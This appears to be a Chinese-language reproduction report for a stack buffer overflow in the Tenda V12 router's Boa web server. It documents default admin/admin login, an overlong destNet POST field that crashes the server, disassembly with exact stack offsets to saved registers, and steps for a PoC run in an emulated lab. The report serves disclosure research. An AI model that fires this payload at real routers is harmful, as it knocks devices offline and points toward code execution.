# VULN-v12-cmdi1-formipv6route —— Tenda V12 V56.1.1.11 `/boaform/formIPv6Routing` `destNet` 参数栈缓冲区溢出（Boa 崩溃）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Tenda V12，固件 V56.1.1.11（MIPS32 大端 / uClibc 0.9.33；镜像 digest
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`）
- 发现来源：本轮用户要求深挖超危/高危漏洞（命令注入线 1，boa handler 切片 1 的 handler 逐个审）；
  本轮不是单 CVE 种子流程，未做 NVD 扩展。
- 漏洞组件：厂商 `boa`（Boa/0.93.15，`/bin/boa`，**未改动**）的 handler `formIPv6Route`
  （`0x4b478c`，由 `boaFormDefine` 以 `formIPv6Routing` 注册，注册调用点 `0x4257d4`，
  URL `/boaform/formIPv6Routing`）
- 触发：管理员登录（默认 `admin`/`admin`）后，向 `/boaform/formIPv6Routing` 发
  `application/x-www-form-urlencoded` POST，字段 `destNet=<≥220 字节的串>`（**不需要**其它门控字段）
- 可观察现象（对照 → 触发）：
  - 对照 1：`destNet=::1`（3 字节）→ `HTTP 301 → /ipv6Routing.asp`，随后
    `GET /admin/login.asp` → 200，Boa 存活
  - 对照 2：`destNet` 219 字节（比 saved `$fp` 差 1 字节）→ `HTTP 301`，Boa 存活
  - 触发：`destNet` 220 字节 → handler 回 `HTTP 301` 后 **Boa 进程死亡**；随后的
    `GET /admin/login.asp` 收到 `RST, ACK`（pcap 帧 89/91），3 次存活探测全部连接失败
- 证据（本目录）：
  - `evidence/VULN-v12-cmdi1-formipv6route.pcap` —— 91 帧真实抓包（30,980 字节，sha256 见
    `evidence/SHA256SUMS`）
  - `poc/vuln-v12-cmdi1-formipv6route.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告 —— 含静态反汇编、pcap 逐帧摘要、实测阈值与边界

## 2. 前置条件与边界

- 需要：能访问设备管理口 TCP 80（Boa 的 `/boaform/` 接口）。
- 需要管理员会话：`boa.conf` 配了 `Auth /boaform/admin /var/boaUser.passwd`，未登录的
  `POST /boaform/formIPv6Routing` 被 Boa 网关 302 到 `/admin/login.asp`，handler 不执行。
  登录 `POST /boaform/admin/formLogin`（`save=Login&username=admin&password=admin`）→
  `301 /easySet.html`；Boa 按**源 IP** 记住授权，不设 cookie。默认凭据来自
  `/etc/config_default.xml` 的 `SUSER_NAME=admin`、`SUSER_PASSWORD=admin`（本镜像 entry 把它们
  写进 MIB）。
  - 另有一条独立的既有复现可绕开登录（`VULN-v12-misc-authbypass`：`auth_authorize` 前缀边界
    缺陷，未授权可达任意 handler）。本报告只按「管理员会话」路径复现，不依赖那条缺陷。
- 门控：`delV6Route` 与 `delAllV6Route` 为空时（`0x4b4a80 beqz -> 0x4b4c10`）直接进入
  destNet 处理块；**不需要** `addV6Route`/`updateV6Route` 等字段（它们在本块之后才被读取）。
- 未覆盖 / 未验证（如实边界）：
  - 只证明到「栈溢出 → Boa 崩溃（DoS）」，**未**做 ROP / 可控 `$ra` 验证，不声称 RCE
    （saved `$ra` 距目的缓冲区 224 字节；长度 ≥224 时即可覆盖 `$ra`，本轮只做到 NUL 落
    saved `$fp` 即崩溃）；
  - 未在物理设备上验证；未验证 WAN 侧可达性。

## 3. 复现环境

- 镜像：`docker image inspect --format '{{.Id}}'` →
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`
  （镜像名按脱敏约定不写前缀，用 `docker images --format '{{.Repository}}:{{.Tag}}' |
  grep ':56.1.1.11$'` 自发现）。
- 启动：`docker run -itdP --name <name> <image>`（`-P` 每次分配不同宿主端口，
  `docker port <name> 80/tcp` 现查；容器无提权参数）。就绪约 1–2 秒。
- 与真实设备的差异（仿真垫片，厂商 `boa` 原样未改，详见仓库 README）：
  1. 厂商 MIPS32 二进制经 `qemu-mips-static` + `chroot /v12root` 运行。
  2. `/bin/configd` 打了 `mib_init()` 强制成功的补丁，MIB 只有 entry 播种的
     `SUSER_NAME`/`SUSER_PASSWORD` 等少数项。
  3. **崩溃后 Boa 不会被 entry.sh 的 supervisor 拉起**：判活是
     `/busybox ps | /busybox grep -q 'qemu-mips-static /bin/boa'`，`ps` 输出包含 `grep`
     自身命令行（含该串），恒为真。触发崩溃后容器里 Boa 一直死着，**复跑（包括
     `repro-verify.sh` 再跑一遍 PoC）前必须 `docker restart`**。
  4. `docker restart` 之后 `-P` 的宿主端口**可能变化**，重启后重新 `docker port` 取端口。

## 4. 复现步骤（可重跑）

```bash
# 0) 镜像自发现 + 起新容器（每次触发崩溃后重来都从这步起）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56\.1\.1\.11$' | head -1)
docker run -itdP --name v12lab "$IMG"
PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
#   等 /admin/login.asp 返回 200（约 1–2 秒）

# 1) 单独跑 PoC（自带对照 + 触发）
REPRO_NONCE=RV-local-0000000000000003 \
  python3 poc/vuln-v12-cmdi1-formipv6route.py --target "http://127.0.0.1:$PORT"

# 2) 抓包 + 跑 PoC + 归档 + 回写 MANIFEST（macOS 无 /proc，用手工抓包路径）
KIT=/path/to/vul/kit
export PATH=/path/to/build/work/bin:$PATH     # Darwin 没有 timeout(1)，需要 GNOME timeout 垫片
bash "$KIT/scripts/capture-pcap.sh" start VULN-v12-cmdi1-formipv6route \
     --port "$PORT" --iface lo0 --max-secs 20
#   记下 STARTED 行的 nonce
NONCE=RV-xxxxxxxxxxxxxxxxxxxxxxxx
REPRO_NONCE=$NONCE python3 poc/vuln-v12-cmdi1-formipv6route.py --target "http://127.0.0.1:$PORT"
#   等 dumpcap 按 --max-secs 自己退出（pid 在 ~/.cache/vuln-repro-capture/<tag>/dumpcap.pid）
bash "$KIT/scripts/capture-pcap.sh" stop VULN-v12-cmdi1-formipv6route --summary
python3 <coord>/withlock.py bash "$KIT/scripts/capture-pcap.sh" archive \
     VULN-v12-cmdi1-formipv6route evidence/VULN-v12-cmdi1-formipv6route.pcap
bash "$KIT/scripts/capture-pcap.sh" discard VULN-v12-cmdi1-formipv6route

# 3) 重启容器（上一轮 PoC 已把 Boa 打崩）、取新端口，用同一 nonce 复核并回写 MANIFEST
docker restart v12lab ; PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
#   等 /admin/login.asp 200
python3 <coord>/withlock.py bash "$KIT/scripts/repro-verify.sh" \
     poc/vuln-v12-cmdi1-formipv6route.py --target "http://127.0.0.1:$PORT" \
     --cve VULN-v12-cmdi1-formipv6route --nonce "$NONCE" --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-v12-cmdi1-formipv6route.pcap`，91 帧，30,980 字节，sha256
  `9998935aaa9340f7490dec3b0c40ec651c703a312cee052e9466a16d171a2766`
- 抓包参数（`evidence/MAP.tsv`）：iface `lo0`，filter `tcp port 56873`，
  2026-12-19T04:58:36Z → 2026-12-19T04:58:57Z，tag `VULN-v12-cmdi1-formipv6route`
- 本次运行 nonce：`RV-1760113925424761f2a18e0f`（`MANIFEST.json` 的 `nonce` 字段）。每个
  HTTP 请求都带 `X-Repro-Nonce` 头；PCAP 原始字节里在 8 帧出现（帧 5,17,29,41,53,65,77,89）：
  `tshark -r evidence/VULN-v12-cmdi1-formipv6route.pcap -Y 'tcp contains "RV-1760113925424761f2a18e0f"' -T fields -e frame.number`

逐帧摘要（`tshark -r ... -Y http -T fields -e frame.number -e http.request.method -e http.request.uri -e http.response.code`）：

| 帧 | 请求 | 响应帧 | 响应 | 说明 |
|---|---|---|---|---|
| 5 | `GET /admin/login.asp` | 9 | `200` | 基线：Boa 在线 |
| 17 | `POST /boaform/admin/formLogin` | 21 | `301 → /easySet.html` | 登录 admin/admin |
| 29 | `POST /boaform/formIPv6Routing`（CL 45，`destNet=%3A%3A1&submit-url=%2Fipv6Routing.asp`） | 33 | `301 → /ipv6Routing.asp` | 对照 1：3 字节，正常返回 |
| 41 | `GET /admin/login.asp` | 45 | `200` | 对照 1：Boa 存活 |
| 53 | `POST /boaform/formIPv6Routing`（CL 257，`destNet` 219 字节） | 57 | `301 → /ipv6Routing.asp` | 对照 2：差 1 字节到 saved `$fp` |
| 65 | `GET /admin/login.asp` | 69 | `200` | 对照 2：Boa 存活 |
| 77 | `POST /boaform/formIPv6Routing`（CL 258，`destNet` 220 字节） | 81 | `301 → /ipv6Routing.asp` | 触发：NUL 落在 saved `$fp`@`fp+0x188`；响应发出后进程崩溃 |
| 89 | `GET /admin/login.asp` | — | **`RST, ACK`（帧 91）** | 触发后 Boa 已死，存活探测被重置（无 HTTP 响应） |

### 5.2 静态（厂商 `boa` 未改，反汇编）

`formIPv6Route` @ `0x4b478c`（`work/rootfs/bin/boa`，MIPS32 大端）：

```
0x4b4798  addiu $sp, $sp, -0x190        ; frame = 0x190
0x4b479c  sw    $ra, 0x18c($sp)         ; saved $ra
0x4b47a0  sw    $fp, 0x188($sp)         ; saved $fp
0x4b47b8  addiu $t8, $fp, 0xac
0x4b47c4  addiu $a2, $zero, 0x5d
0x4b47c8  jalr  memset                  ; memset(fp+0xac, 0, 93)  <- 93 字节的 destNet 缓冲区
...
0x4b47e4  boaGetVar(req, "delV6Route", "")     ; 非空 -> 删除分支
0x4b4a54  boaGetVar(req, "delAllV6Route", "")
0x4b4a80  beqz  $t8, 0x4b4c10           ; 两个都为空 -> 进入 destNet 块
0x4b4c18  boaGetVar(req, "destNet", "") ; -> sw $v0, 0x24($fp)
0x4b4c40  lb    $t8, ($t8)
0x4b4c44  beqz  $t8, 0x4b4c6c           ; destNet 非空才进
0x4b4c4c  addiu $t8, $fp, 0xac          ; dst = fp+0xac
0x4b4c50  move  $a0, $t8
0x4b4c54  lw    $a1, 0x24($fp)          ; src = destNet
0x4b4c58  lw    $t8, -0x6efc($gp)       ; GOT[strcpy] = 0x4cf420
0x4b4c5c  move  $t9, $t8
0x4b4c60  jalr  $t9                     ; strcpy(fp+0xac, destNet)  ← 无长度检查
...
0x4b4c74  boaGetVar(req, "metric", "")  ; 之后才读 metric/interface/nextHop/enable ...
```

- 目的缓冲区：`$fp+0xac`（memset 0x5d = 93 字节）；帧 `0x190`，saved `$fp` 在 `$fp+0x188`
  （距目的 0xdc = 220 字节），saved `$ra` 在 `$fp+0x18c`（距目的 0xe0 = 224 字节）。
- 阈值实测与偏移吻合：`destNet` 长度 L 写入 `0xac..0xac+L`（末尾 NUL 在 `0xac+L`）。
  L=219 → NUL 在 `0x187`，不碰 saved `$fp` → 存活（但 ≥94 字节时已经覆写了 93 字节缓冲区
  之后的局部量，例如 `interface` 缓冲区 `fp+0x10c`，实测 200 字节时 boa 仍存活）；
  L=220 → NUL 在 `0x188`（saved `$fp` 的最高字节）→ 函数返回时 `lw $fp, 0x188($sp)` 得到被破坏的
  帧指针 → 崩溃。

### 5.3 关键响应 / 观测

- 触发帧 77 的请求体：`destNet=AAA…(220 个 A)…&submit-url=%2Fipv6Routing.asp`，
  请求头含 `X-Repro-Nonce: RV-1760113925424761f2a18e0f`。
- 触发帧 77 的响应是 `HTTP/1.0 301 Moved Permanently`（帧 79/81，`Location: /ipv6Routing.asp`）——
  handler 先把重定向发出去，随后在函数返回路径上崩溃。
- 触发后 PoC 的存活探测 `GET /admin/login.asp`（帧 89）收到 `RST, ACK`（帧 91），没有 HTTP 响应。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | `GET /admin/login.asp` | 200 | 200（帧 5/9） |
| 登录 | `POST /boaform/admin/formLogin`（admin/admin） | 301 | 301 → `/easySet.html`（帧 17/21） |
| 对照 1 | `destNet=::1` | 301，存活 | 301 → `/ipv6Routing.asp`；`GET /admin/login.asp` 200（帧 29-45） |
| 对照 2 | `destNet` 219 字节 | 301，存活 | 301；200（帧 53-69） |
| 触发 | `destNet` 220 字节 | 崩溃 | 301 后 Boa 死亡；探测被 RST（帧 77-91） |

判定：`poc/vuln-v12-cmdi1-formipv6route.py` 的 5 条 `[PASS]` 全部成立，退出码 0；
`repro-verify.sh` 复核 PCAP 含本次 nonce、sha/帧数与 `SHA256SUMS` 一致 → `REPRO_VERIFY: PASS`。

## 7. 没测 / 未成功的部分（如实边界）

- **只证明到「栈溢出 → Boa 崩溃（DoS）」**；没有构造可控 `$ra` / ROP / 可控跳转，因此
  **不声称 RCE**。saved `$ra` 距缓冲区 224 字节，长度 ≥224 时会把 `$ra` 写成攻击者字节
  （`0x41414141` 之类），但那只是崩溃地址可控，能否变成代码执行未验证。
- `destNet` 超过 93 字节即越界覆写其后的局部量（`fp+0x10c` 起的 `interface` 等），
  本轮未对这些局部量的后续使用做进一步利用分析（只验证了 220 字节时崩溃）。
- 未在物理设备上验证；未验证 WAN 侧可达性；未验证其它固件版本/型号。

## 8. 参考

- 无公开公告（本轮为自研挖掘，非种子 CVE 流程）；厂商 `boa`（Boa/0.93.15）未改动，
  上述地址与指令均来自 `work/rootfs/bin/boa` 的静态反汇编（`work/boa_syms.txt` 符号表）。
- 相关交付件：`evidence/VULN-v12-cmdi1-formdhcpv6.pcap`、
  `evidence/VULN-v12-cmdi1-formdomainblk.pcap`（同类栈溢出，另两份报告）。
